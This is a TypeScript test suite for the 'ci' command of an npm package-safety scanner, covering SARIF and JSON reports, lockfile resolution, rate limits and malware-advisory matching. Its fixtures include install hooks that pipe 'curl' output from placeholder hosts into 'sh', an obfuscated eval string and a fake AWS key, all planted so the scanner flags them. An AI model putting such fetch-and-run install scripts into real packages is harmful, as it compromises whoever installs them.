import { describe, it } from 'node:test';
import assert from 'node:assert/strict';
import { mkdtempSync, rmSync, writeFileSync, readFileSync, existsSync } from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import Database from 'better-sqlite3';
import { registryMetadata as metadata, runOfflineCli } from './helpers/run-cli.js';

type Fixture = Record<string, unknown>;
interface CiReport {
  dependencyCount: number;
  failed: boolean;
  summary: Record<string, number>;
  packages: Array<{
    name: string; version: string; exists: boolean; level: string; score: number; findingCount: number;
    staticScan?: null; deepScanStatus?: string; error?: string;
    malwareAdvisories?: { status: string; advisories: string[]; sourceSha256?: string };
  }>;
}

const DEFAULT_PACKAGES = {
  lodash: metadata('lodash', ['4.17.21']), chalk: metadata('chalk', ['4.1.2']),
  a: metadata('a'), b: metadata('b', ['2.0.0']), '@scope/c': metadata('@scope/c', ['3.0.0']), d: metadata('d', ['4.0.0']),
};

/** Run the actual CLI, engine, scanner and SQLite cache with only HTTP replaced. */
function runCli(args: string[], packages: Record<string, Fixture> = {}) {
  const home = mkdtempSync(path.join(os.tmpdir(), 'npm-safe-ci-home-'));
  const requestFile = path.join(home, 'requests.jsonl');
  try {
    const result = runOfflineCli(args, home, { ...DEFAULT_PACKAGES, ...packages }, requestFile);
    const requestLog: Array<{ name: string; at: number }> = existsSync(requestFile)
      ? readFileSync(requestFile, 'utf8').trim().split('\n').filter(Boolean).map((line) => JSON.parse(line) as { name: string; at: number }) : [];
    return { stdout: result.stdout, stderr: result.stderr, status: result.status, requests: requestLog.map(({ name }) => name), requestLog };
  } finally { rmSync(home, { recursive: true, force: true }); }
}

function project(manifest: Fixture, test: (dir: string) => void, lock?: Fixture): void {
  const dir = mkdtempSync(path.join(os.tmpdir(), 'npm-safe-ci-'));
  try {
    writeFileSync(path.join(dir, 'package.json'), JSON.stringify({ name: 'fixture', version: '1.0.0', ...manifest }));
    if (lock) writeFileSync(path.join(dir, 'package-lock.json'), JSON.stringify(lock));
    test(dir);
  } finally { rmSync(dir, { recursive: true, force: true }); }
}

function runCi(dir: string, args: string[] = [], packages: Record<string, Fixture> = {}) {
  return runCli(['--db', path.join(dir, 'cache.db'), 'ci', '--dir', dir, '--rate-limit', '100', ...args], packages);
}

describe('CLI ci (offline registry fixtures)', () => {
  it('points SARIF to the dependency declaration without publishing source or absolute paths', () => {
    const fixture = metadata('a', ['1.0.0'], {
      manifest: { scripts: { preinstall: 'curl https://private-marker.invalid/script | sh' } },
    });
    project({}, dir => {
      const input = ['{', '  "info": [{"alias":"a"}],', '  "dependencies": {',
        '    "chalk": "^4",', '    "ali\\u0061s": "npm:a@1.0.0"', '  }', '}'];
      writeFileSync(path.join(dir, 'package.json'), input.join('\r\n'));
      const flags = ['--fail-level', 'unknown'];
      const result = runCi(dir, [...flags, '--sarif'], { a: fixture });
      const json = runCi(dir, [...flags, '--json'], { a: fixture });
      assert.equal(result.status, 2, result.stderr);
      assert.equal(result.status, json.status);
      assert.equal(JSON.parse(json.stdout).registryScope, 'npm-public');
      const { version, runs: [run] } = JSON.parse(result.stdout);
      assert.equal(version, '2.1.0');
      assert.equal(run.tool.driver.name, 'npm-safe');
      assert.equal(run.properties.failed, true);
      assert.equal(run.results.length, 1);
      const [alert] = run.results;
      assert.equal(alert.level, 'error');
      assert.equal(alert.ruleId, 'npm-safe/critical');
      assert.ok(run.tool.driver.rules.some((r: { id: string }) => r.id === alert.ruleId));
      assert.equal(alert.properties.package, 'a@1.0.0');
      assert.deepEqual(alert.properties.blockingReasons, JSON.parse(json.stdout).packages[1].blockingReasons);
      assert.deepEqual(alert.locations[0].physicalLocation, { artifactLocation: { uri: 'package.json' }, region: { startLine: 5 } });
      assert.doesNotMatch(result.stdout, /private-marker|curl |npm-safe-ci-|codeSnippet|registry\.npmjs/);
    });
  });

  it('keeps incomplete cached checks blocking and distinguishes missing packages and scan errors', () => {
    project({ dependencies: { a: '1.0.0', missing: '1.0.0', b: '9.0.0' } }, dir => {
      assert.equal(runCi(dir, ['--deep', '--json']).status, 2);
      const result = runCi(dir, ['--sarif']);
      assert.equal(result.status, 2);
      const [{ results }] = JSON.parse(result.stdout).runs;
      assert.deepEqual(results.map((r: { ruleId: string }) => r.ruleId),
        ['npm-safe/incomplete', 'npm-safe/unavailable', 'npm-safe/scan-error']);
      assert.doesNotMatch(result.stdout, /no published version matching|npm-safe-ci-/);
    });
  });

  it('keeps advisory-level review separate from a failing gate and emits a clean empty run', () => {
    project({}, dir => {
      const clean = runCi(dir, ['--sarif']);
      assert.equal(clean.status, 0);
      assert.deepEqual(JSON.parse(clean.stdout).runs[0].results, []);
      writeFileSync(path.join(dir, 'package.json'), JSON.stringify({ dependencies: { a: '*' } }));
      const fixture = { a: metadata('a', ['1.0.0'], { readme: 'eval("\\x48\\x65\\x6c\\x6c\\x6f")' }) };
      const warn = runCi(dir, ['--sarif'], fixture);
      assert.equal(warn.status, 0, warn.stderr);
      assert.equal(JSON.parse(warn.stdout).runs[0].results[0].level, 'warning');
      const block = runCi(dir, ['--sarif', '--fail-level', 'suspicious'], fixture);
      assert.equal(block.status, 2);
      assert.equal(JSON.parse(block.stdout).runs[0].results[0].level, 'error');
    });
  });

  it('rejects two output formats before starting a scan', () => {
    project({ dependencies: { a: '*' } }, dir => {
      for (const flags of [['ci', '--json'], ['--json', 'ci']]) {
        const result = runCli([...flags, '--dir', dir, '--sarif']);
        assert.equal(result.status, 1);
        assert.deepEqual(result.requests, []);
        assert.equal(result.stdout, '');
      }
    });
  });

  it('uses the selected installation key and line in every package-lock format', () => {
    for (const lockfileVersion of [1, 2, 3]) {
      const tree = lockfileVersion === 1 ? { dependencies: { a: { version: '1.0.0', requires: { absent: '*' },
        dependencies: { absent: { version: '1.0.0' } } } } }
        : { packages: { '': {}, 'node_modules/a': { version: '1.0.0', dependencies: { absent: '*' } },
          'node_modules/a/node_modules/absent': { version: '1.0.0' } } };
      project({ dependencies: { a: '*' } }, dir => {
        const text = JSON.stringify({ lockfileVersion, ...tree }, null, 2);
        const line = text.split('\n').findIndex(s => s.includes('absent": {')) + 1;
        writeFileSync(path.join(dir, 'package-lock.json'), text);
        const result = runCi(dir, ['--lockfile', '--prod', '--sarif']);
        assert.equal(result.status, 2, result.stderr);
        const [alert] = JSON.parse(result.stdout).runs[0].results;
        assert.equal(alert.properties.package, 'absent@1.0.0');
        assert.deepEqual(alert.locations[0].physicalLocation,
          { artifactLocation: { uri: 'package-lock.json' }, region: { startLine: line } });
      });
    }
  });

  it('fails when no package.json exists', () => {
    const dir = mkdtempSync(path.join(os.tmpdir(), 'npm-safe-ci-empty-'));
    try {
      const result = runCi(dir);
      assert.equal(result.status, 1);
      assert.match(result.stderr, /package.json/);
      assert.deepEqual(result.requests, []);
    } finally { rmSync(dir, { recursive: true, force: true }); }
  });

  it('passes an empty project without registry requests', () => {
    project({}, (dir) => {
      const result = runCi(dir, ['--json']);
      assert.equal(result.status, 0, result.stderr);
      const report = JSON.parse(result.stdout) as CiReport;
      assert.equal(report.dependencyCount, 0);
      assert.equal(report.failed, false);
      assert.deepEqual(result.requests, []);
    });
  });

  it('rejects invalid fail levels including inherited property names', () => {
    project({}, (dir) => {
      for (const level of ['banana', 'constructor', '__proto__']) {
        const result = runCi(dir, ['--fail-level', level]);
        assert.equal(result.status, 1);
        assert.ok(result.stderr.includes(level));
        assert.deepEqual(result.requests, []);
      }
    });
  });

  it('rejects an invalid rate limit before fetching', () => {
    project({}, (dir) => {
      for (const rate of ['abc', '1junk', '1.5', '0', '-1', 'Infinity', '9007199254740992']) {
        const result = runCi(dir, ['--rate-limit', rate]);
        assert.equal(result.status, 1, rate);
        assert.ok(result.stderr.length > 0);
        assert.deepEqual(result.requests, []);
      }
    });
  });

  it('applies the configured rate to successive package checks', () => {
    project({ dependencies: { a: '1.0.0', b: '2.0.0' } }, (dir) => {
      const result = runCi(dir, ['--rate-limit', '1', '--json']);
      assert.equal(result.status, 0, result.stderr);
      assert.deepEqual(result.requests, ['a', 'b']);
      assert.ok(result.requestLog[1].at - result.requestLog[0].at >= 900, JSON.stringify(result.requestLog));
    });
  });

  it('scans the requested manifest version, range and tag instead of latest', () => {
    const fixture = metadata('a', ['1.0.0', '1.1.0', '2.0.0'], { 'dist-tags': { latest: '2.0.0', previous: '1.0.0' } });
    for (const [selector, expected] of [['1.0.0', '1.0.0'], ['^1', '1.1.0'], ['previous', '1.0.0']]) {
      project({ dependencies: { a: selector } }, (dir) => {
        const result = runCi(dir, ['--json'], { a: fixture });
        assert.equal(result.status, 0, `${result.stderr}\n${result.stdout}`);
        assert.equal((JSON.parse(result.stdout) as CiReport).packages[0].version, expected);
      });
    }
  });

  it('resolves an npm alias to the published package and requested version', () => {
    project({ dependencies: { alias: 'npm:@scope/c@^3' } }, (dir) => {
      const result = runCi(dir, ['--json']);
      assert.equal(result.status, 0, result.stderr);
      const report = JSON.parse(result.stdout) as CiReport;
      assert.equal(report.packages[0].name, '@scope/c');
      assert.equal(report.packages[0].version, '3.0.0');
      assert.deepEqual(result.requests, ['@scope/c']);
    });
  });

  it('fails a missing requested version rather than scanning latest', () => {
    project({ dependencies: { a: '9.0.0' } }, (dir) => {
      const result = runCi(dir, ['--json']);
      assert.equal(result.status, 2, result.stderr);
      const report = JSON.parse(result.stdout) as CiReport;
      assert.equal(report.failed, true);
      assert.match(report.packages[0].error ?? '', /no published version matching/);
    });
  });

  it('reports the advisory for a removed locked release in JSON and text without claiming a content scan', () => {
    const name = 'removed-ci-fixture', version = '1.0.0', missing = 'missing-ci-fixture';
    const id = 'MAL-2026-123', sourceSha256 = 'a'.repeat(64);
    const lock = { lockfileVersion: 3, packages: {
      '': {}, [`node_modules/${name}`]: { version }, [`node_modules/${missing}`]: { version },
    } };
    project({}, (dir) => {
      const indexPath = path.join(dir, 'malware-index.sqlite');
      const index = new Database(indexPath);
      try {
        index.exec('PRAGMA application_id=0x4E534D49; PRAGMA user_version=1; CREATE TABLE metadata(key,value);' +
          'CREATE TABLE versions(name,version,id); CREATE TABLE ranges(name,id,events);');
        index.prepare('INSERT INTO metadata VALUES(?,?)').run('sha256', sourceSha256);
        index.prepare('INSERT INTO versions VALUES(?,?,?)').run(name, version, id);
      } finally { index.close(); }

      const previousIndex = process.env.NPM_SAFE_MALWARE_INDEX;
      process.env.NPM_SAFE_MALWARE_INDEX = indexPath;
      try {
        const packages = { [name]: metadata(name, ['2.0.0']) };
        const flags = ['--lockfile', '--local-first', '--fail-level', 'unknown'];
        const json = runCi(dir, [...flags, '--json'], packages);
        assert.equal(json.status, 2, json.stderr);
        const report = JSON.parse(json.stdout) as CiReport;
        assert.equal(report.failed, true);
        assert.deepEqual(report.summary, { safe: 0, suspicious: 0, dangerous: 1, unknown: 1, errors: 0, deepIncomplete: 1 });
        const removed = report.packages.find(pkg => pkg.name === name)!;
        assert.equal(removed.version, version);
        assert.equal(removed.exists, false);
        assert.equal(removed.level, 'dangerous');
        assert.equal(removed.findingCount, 1);
        assert.equal(removed.staticScan, null);
        assert.equal(removed.deepScanStatus, undefined);
        assert.equal(removed.error, undefined);
        assert.equal(removed.malwareAdvisories?.status, 'matched');
        assert.deepEqual(removed.malwareAdvisories?.advisories, [id]);
        assert.equal(removed.malwareAdvisories?.sourceSha256, sourceSha256);
        const control = report.packages.find(pkg => pkg.name === missing)!;
        assert.equal(control.exists, false);
        assert.equal(control.level, 'unknown');
        assert.match(control.error ?? '', /not found on the registry/);
        assert.equal(control.malwareAdvisories, undefined);
        assert.deepEqual([...new Set(json.requests)].sort(), [name, missing].sort());

        const text = runCi(dir, flags, packages);
        assert.equal(text.status, 2, text.stderr);
        assert.ok(text.stdout.split('\n').some(line => line.includes(`[dangerous] ${name}@${version}`) && line.includes('not found on the registry')));
        assert.ok(text.stdout.includes(id));
        assert.ok(text.stdout.includes(`[error] ${missing}`));
        assert.deepEqual([...new Set(text.requests)].sort(), [name, missing].sort());
      } finally {
        if (previousIndex === undefined) delete process.env.NPM_SAFE_MALWARE_INDEX;
        else process.env.NPM_SAFE_MALWARE_INDEX = previousIndex;
      }
    }, lock);
  });

  it('fails closed on unsupported manifest sources before any registry request', () => {
    for (const spec of ['file:../a', 'git+https://example.invalid/a', 'https://registry.npmjs.org/a/-/a-1.0.0.tgz', 'workspace:*']) {
      project({ dependencies: { a: spec } }, (dir) => {
        const result = runCi(dir, ['--json']);
        assert.equal(result.status, 1, spec);
        assert.match(result.stderr, /Cannot scan dependency a/);
        assert.deepEqual(result.requests, []);
      });
    }
  });

  it('rejects conflicting manifest selectors before fetching and uses locks to resolve them', () => {
    project({ dependencies: { a: '1.0.0' }, devDependencies: { a: '2.0.0' } }, (dir) => {
      const result = runCi(dir, ['--json']);
      assert.equal(result.status, 1, result.stderr);
      assert.match(result.stderr, /Conflicting manifest selectors.*--lockfile/);
      assert.deepEqual(result.requests, []);
      const locked = runCi(dir, ['--json', '--lockfile'], { a: metadata('a', ['1.0.0', '2.0.0']) });
      assert.equal(locked.status, 0, locked.stderr);
      assert.equal((JSON.parse(locked.stdout) as CiReport).packages[0].version, '2.0.0');
    }, { lockfileVersion: 3, packages: { '': {}, 'node_modules/a': { version: '2.0.0' } } });
  });

  it('scans safe fixture metadata through the actual engine and prints text results', () => {
    project({ dependencies: { lodash: '^4.17.21' } }, (dir) => {
      const result = runCi(dir);
      assert.equal(result.status, 0, result.stderr);
      assert.ok(result.stdout.includes('lodash@4.17.21'));
      assert.ok(result.stdout.includes('Passed'));
      assert.deepEqual(result.requests, ['lodash']);
    });
  });

  it('outputs machine-readable JSON and omits direct dev dependencies with --prod', () => {
    project({ dependencies: { lodash: '^4' }, devDependencies: { chalk: '^4' } }, (dir) => {
      const result = runCi(dir, ['--prod', '--json']);
      assert.equal(result.status, 0, result.stderr);
      const report = JSON.parse(result.stdout) as CiReport;
      assert.equal(report.dependencyCount, 1);
      assert.equal(report.failed, false);
      assert.deepEqual(report.packages.map(({ name, version }) => ({ name, version })), [{ name: 'lodash', version: '4.17.21' }]);
      assert.deepEqual(result.requests, ['lodash']);
    });
  });

  it('fails when --lockfile is used without a lockfile', () => {
    project({}, (dir) => {
      const result = runCi(dir, ['--lockfile']);
      assert.equal(result.status, 1);
      assert.match(result.stderr, /package-lock.json/);
      assert.deepEqual(result.requests, []);
    });
  });

  it('keeps exact locked versions, distinct installed versions and deduplicated identical identities', () => {
    project({ dependencies: { lodash: '^4' } }, (dir) => {
      const result = runCi(dir, ['--lockfile', '--json'], { lodash: metadata('lodash', ['4.17.20', '4.17.21', '4.18.1']) });
      assert.equal(result.status, 0, result.stderr);
      const report = JSON.parse(result.stdout) as CiReport;
      assert.equal(report.dependencyCount, 3);
      assert.deepEqual(report.packages.map(({ name, version }) => `${name}@${version}`).sort(), ['a@1.0.0', 'lodash@4.17.20', 'lodash@4.17.21']);
      assert.ok(report.packages.every((pkg) => !pkg.error));
    }, { lockfileVersion: 3, packages: {
      '': { dependencies: { lodash: '^4' } },
      'node_modules/lodash': { version: '4.17.21' },
      'node_modules/a': { version: '1.0.0' },
      'node_modules/a/node_modules/lodash': { version: '4.17.20' },
      'node_modules/duplicate/node_modules/lodash': { version: '4.17.21' },
    } });
  });

  it('scans scoped and nested packages from a lockfile', () => {
    project({}, (dir) => {
      const result = runCi(dir, ['--lockfile', '--json']);
      assert.equal(result.status, 0, result.stderr);
      const report = JSON.parse(result.stdout) as CiReport;
      assert.equal(report.dependencyCount, 4);
      assert.deepEqual(report.packages.map(({ name, version }) => `${name}@${version}`).sort(), ['@scope/c@3.0.0', 'a@1.0.0', 'b@2.0.0', 'd@4.0.0']);
    }, { lockfileVersion: 3, packages: {
      '': {}, 'node_modules/a': { version: '1.0.0' }, 'node_modules/b': { version: '2.0.0' },
      'node_modules/@scope/c': { version: '3.0.0' }, 'node_modules/a/node_modules/d': { version: '4.0.0' },
    } });
  });

  it('retains the production transitive tree and excludes unrelated development packages', () => {
    project({ dependencies: { a: '^1' }, devDependencies: { chalk: '^4' } }, (dir) => {
      const result = runCi(dir, ['--lockfile', '--prod', '--json']);
      assert.equal(result.status, 0, result.stderr);
      const report = JSON.parse(result.stdout) as CiReport;
      assert.equal(report.dependencyCount, 4);
      assert.deepEqual(report.packages.map(({ name }) => name).sort(), ['@scope/c', 'a', 'b', 'd']);
      assert.ok(!result.requests.includes('chalk'));
    }, { lockfileVersion: 3, packages: {
      '': { name: 'fixture', version: '1.0.0' },
      'node_modules/a': { version: '1.0.0', dependencies: { b: '^2', d: '^4' }, peerDependencies: { '@scope/c': '^3' } },
      'node_modules/b': { version: '2.0.0' }, 'node_modules/a/node_modules/d': { version: '4.0.0' },
      'node_modules/@scope/c': { version: '3.0.0' }, 'node_modules/chalk': { version: '4.1.2', dev: true },
    } });
  });

  for (const count of [3, 4]) {
    it(`blocks ${count} actual critical findings at score ${count === 3 ? 25 : 0} with exit code 2`, () => {
      const name = 'critical-policy-fixture';
      const scripts = Object.fromEntries(['preinstall', 'install', 'postinstall'].map((key) => [key, 'curl https://payload.invalid/content | sh']));
      const fixture = metadata(name, ['1.0.0'], {
        manifest: { scripts },
        readme: count === 4 ? `Synthetic fixture key: AKIA${'A'.repeat(16)}` : '',
      });
      project({ dependencies: { [name]: '1.0.0' } }, (dir) => {
        for (const threshold of [[], ['--fail-level', 'unknown']]) {
          const result = runCi(dir, ['--json', ...threshold], { [name]: fixture });
          assert.equal(result.status, 2, `${result.stderr}\n${result.stdout}`);
          const report = JSON.parse(result.stdout) as CiReport;
          assert.equal(report.failed, true);
          assert.equal(report.packages[0].score, count === 3 ? 25 : 0);
          assert.equal(report.packages[0].findingCount, count);
          assert.equal(report.packages[0].level, 'dangerous');
        }
      });
    });
  }

  it('fails closed before fetching an unsupported external locked archive', () => {
    project({}, (dir) => {
      const result = runCi(dir, ['--lockfile', '--json']);
      assert.equal(result.status, 1);
      assert.match(result.stderr, /non-npm registry archive/);
      assert.doesNotMatch(result.stdout + result.stderr, /private-marker|mirror\.invalid/);
      assert.deepEqual(result.requests, []);
    }, { lockfileVersion: 3, packages: { '': {}, 'node_modules/a': { version: '1.0.0', resolved: 'https://reader:private-marker@mirror.invalid/a.tgz?sig=private-marker' } } });
  });
});
